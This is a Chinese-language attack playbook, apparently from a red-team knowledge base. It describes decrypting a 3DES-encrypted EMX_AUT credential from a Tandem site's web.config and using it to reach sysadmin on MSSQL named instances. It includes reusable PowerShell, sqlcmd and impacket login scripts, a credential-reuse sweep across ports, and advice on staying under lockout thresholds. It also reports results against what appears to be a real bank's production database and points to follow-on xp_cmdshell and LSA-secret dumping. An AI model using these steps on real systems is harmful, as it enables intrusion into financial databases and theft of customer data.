# Tandem 站点 EMX_AUT 配置口令 → MSSQL 多命名实例 sysadmin

## 前置条件

1. **拿到 Tandem 站点的 web.config**（任一途径即可）：宿主机任意文件读、`\\HOST\C$` 管理共享、webshell、站点备份/发布包、SQL 侧 OPENROWSET(BULK) 读文件。
   典型位置：`D:\Aplicaciones\SitiosMigrados\Tandem-bmv\web.config`。
2. 该文件中有形如：
   ```xml
   <add key="EMX_AUT" value="<BASE64 密文>" />
   ```
   解密后是 `key=value` 分隔的连接配置，含 `prod_User` / `prod_Password` / `prod_Server` / `prod_Database`（可能还有 desa_/qa_ 前缀的同类字段）。
3. **能发 TDS 连接**：内网任意已控主机（Windows 上直接用 PowerShell，Linux 用 impacket/sqlcmd）。
4. **知道候选实例端口**：命名实例的动态端口需先枚举（SQL Browser UDP 1434 查询、主机端口扫描、或其它配置/注册表里已有的连接串）。

> 注意：密文与明文口令都不要贴公网、不要写进报告正文；解密在隔离主机上做。

## 步骤 1：离线还原 EMX_AUT

EMX_AUT 不是哈希也不是不可逆信封，而是 **3DES-CBC 可逆加密**（.NET `TripleDESCryptoServiceProvider`，CBC + PKCS7 padding，密钥/IV 取自站点配置或程序集常量）。

- 解出来应是可读 ASCII 的配置串（内含 `prod_User=` / `prod_Password=`）。
- 判据：解出的串能按 `;`/`&`/换行切出 key=value，且 `prod_Server` 指向内网 SQL 主机。
- 常见失败原因：① 密钥材料取错（不同站点/环境用不同 key）；② 密文被截断/多了一层 Base64；③ 实际是 XML 序列化后的 `IV+Cipher` 拼接（先按前 8 字节切 IV 再解 CBC）。
- 先做一次"解出来含冒号或等号且全可打印"的自检，再拿它去连库，避免把无意义字节当口令刷登录。

## 步骤 2：单发登录 + 一次性判权（PowerShell System.Data.SqlClient）

无需 sqlcmd，适合在只有 aspx 中继 / 低权 Windows 会话里跑：

```powershell
$cs = 'Server=<HOST>,<PORT>;User ID=<SQL_USER>;Password=<SQL_PASS>;TrustServerCertificate=True;Connect Timeout=10'
$c  = New-Object System.Data.SqlClient.SqlConnection $cs
$c.Open()
$q = $c.CreateCommand()
$q.CommandText = "SELECT SUSER_SNAME() AS u, ORIGINAL_LOGIN() AS o, DB_NAME() AS d,
                         IS_SRVROLEMEMBER('sysadmin') AS sa,
                         HAS_PERMS_BY_NAME(NULL,NULL,'CONTROL SERVER') AS cs"
$r = $q.ExecuteReader()
while ($r.Read()) { "$($r['u'])|$($r['o'])|$($r['d'])|$($r['sa'])|$($r['cs'])" }
$c.Close()
```

等价 sqlcmd：
```bash
sqlcmd -S <HOST>,<PORT> -U '<SQL_USER>' -P '<SQL_PASS>' -l 10 -C -h -1 \
  -Q "SET NOCOUNT ON; SELECT SUSER_SNAME(), DB_NAME(), IS_SRVROLEMEMBER('sysadmin'), HAS_PERMS_BY_NAME(NULL,NULL,'CONTROL SERVER')"
```

**判据**：`sa=1` 且 `cs=1` → 该登录是 sysadmin / CONTROL SERVER。
只有 `sa=0` 但能连 → 仍值得试只读业务库，但不要按"已控制实例"上报。

## 步骤 3：同口令横向复用同主机其它实例

同一台 Windows 主机上装了多个命名实例时，应用服务账号常被同一批运维脚本加到**多个实例**里，且都是 sysadmin。做法：只改 `Server=` 的端口，逐实例发 1 次登录。

本环境实测结果（同一口令、同一主机）：

| 端口 | 实例 | 结果 |
|---|---|---|
| 64398 | SO_EMERIX_PROD | 登录成功，DB_NAME=emt_<tenant>_prod，sysadmin=1，CONTROL SERVER=1 |
| 50092 | SO_EMERIX_DESA | 登录成功，sysadmin=1 |
| 其余 15 个端口 | 各业务实例 | 全部 `18456 Login failed for user` |
| 另 4 个端口 + 同租户另一台 SQL 主机的 1433 | — | TCP 积极拒绝（无监听） |

结论形态：**"一份口令覆盖 2/17 个实例"**——是"部分实例复用"，不是全网通用口令，报告里必须写清楚覆盖率，否则会被判为夸大。

## 步骤 4：只读取证（证明数据面可达，不做写入）

```sql
-- 权限与身份
SELECT SUSER_SNAME(), ORIGINAL_LOGIN(), DB_NAME(),
       IS_SRVROLEMEMBER('sysadmin'), HAS_PERMS_BY_NAME(NULL,NULL,'CONTROL SERVER');

-- 库/表规模（只读）
SELECT COUNT(*) FROM <DB>.sys.tables;
SELECT TOP 10 name FROM <DB>.sys.tables ORDER BY name;

-- 业务数据面抽样（打码输出，不导出全量）
SELECT TOP 5 * FROM <DB>.dbo.<核心表>;
```

本环境实测：`emt_<tenant>_prod.sys.tables` 返回 **280 张表**，含 personas / cuentas / tarjetas / prestamos / movimientos / acciones / cartas / wf_usuarios / sysowners 等（客户、账户、卡、贷款、催收工作流），msdb 亦可读。

## 失败排查

| 现象 | 含义 | 处理 |
|---|---|---|
| `Login failed for user '<user>'.` (18456) | 该实例没有这个登录，或口令在该实例不同 | 正常现象；继续下一个端口，**不要**反复重试同一实例 |
| `TCP Provider: 由于目标计算机积极拒绝` / connection refused | 端口无监听（实例停机或端口猜错） | 先重扫端口/查 SQL Browser，不要当凭据错误 |
| 登录成功但 `sa=0` | 该实例未把该登录加进 sysadmin | 用 `HAS_PERMS_BY_NAME` 再确认；按实际权限降级上报 |
| `The certificate chain was issued by an authority that is not trusted` | 未信任自签证书 | 加 `TrustServerCertificate=True`（.NET）/ `-C`（sqlcmd）/ `Encrypt=False` |
| 连上但很快断开、`Login failed` 且账号被锁 | 口令喷洒触发了策略 | 每实例 ≤1~2 次，账号锁定是高价值资产自伤 |
| 解密出来的口令直接当密码但 18456 | 解出的可能是旧的/开发环境的字段（desa_ vs prod_） | 对该环境的每个 user/password 字段组合各试 1 次，别猜 |

## 可直接复用的脚本骨架（Python / impacket，Linux 侧）

```python
from impacket.tds import MSSQL
host, port, user, pwd = "<HOST>", <PORT>, "<SQL_USER>", "<SQL_PASS>"
m = MSSQL(host, port)
m.connect()
ok = m.login(None, user, pwd, host, None, False)   # 成功返回 True/None 视版本
if ok is not False:
    m.sql_query("SELECT SUSER_SNAME(), DB_NAME(), IS_SRVROLEMEMBER('sysadmin')")
```

## 归属与闭环

- 读到 sysadmin 后，后续动作（xp_cmdshell / OPENROWSET 读宿主文件 / reg save + secretsdump 提 LSA）见库内对应条目，本条只负责**拿到库身份**。
- 凭据来源是配置解密，不是爆破，报告里要写清"离线还原"而非"口令爆破"，避免误判为噪声攻击。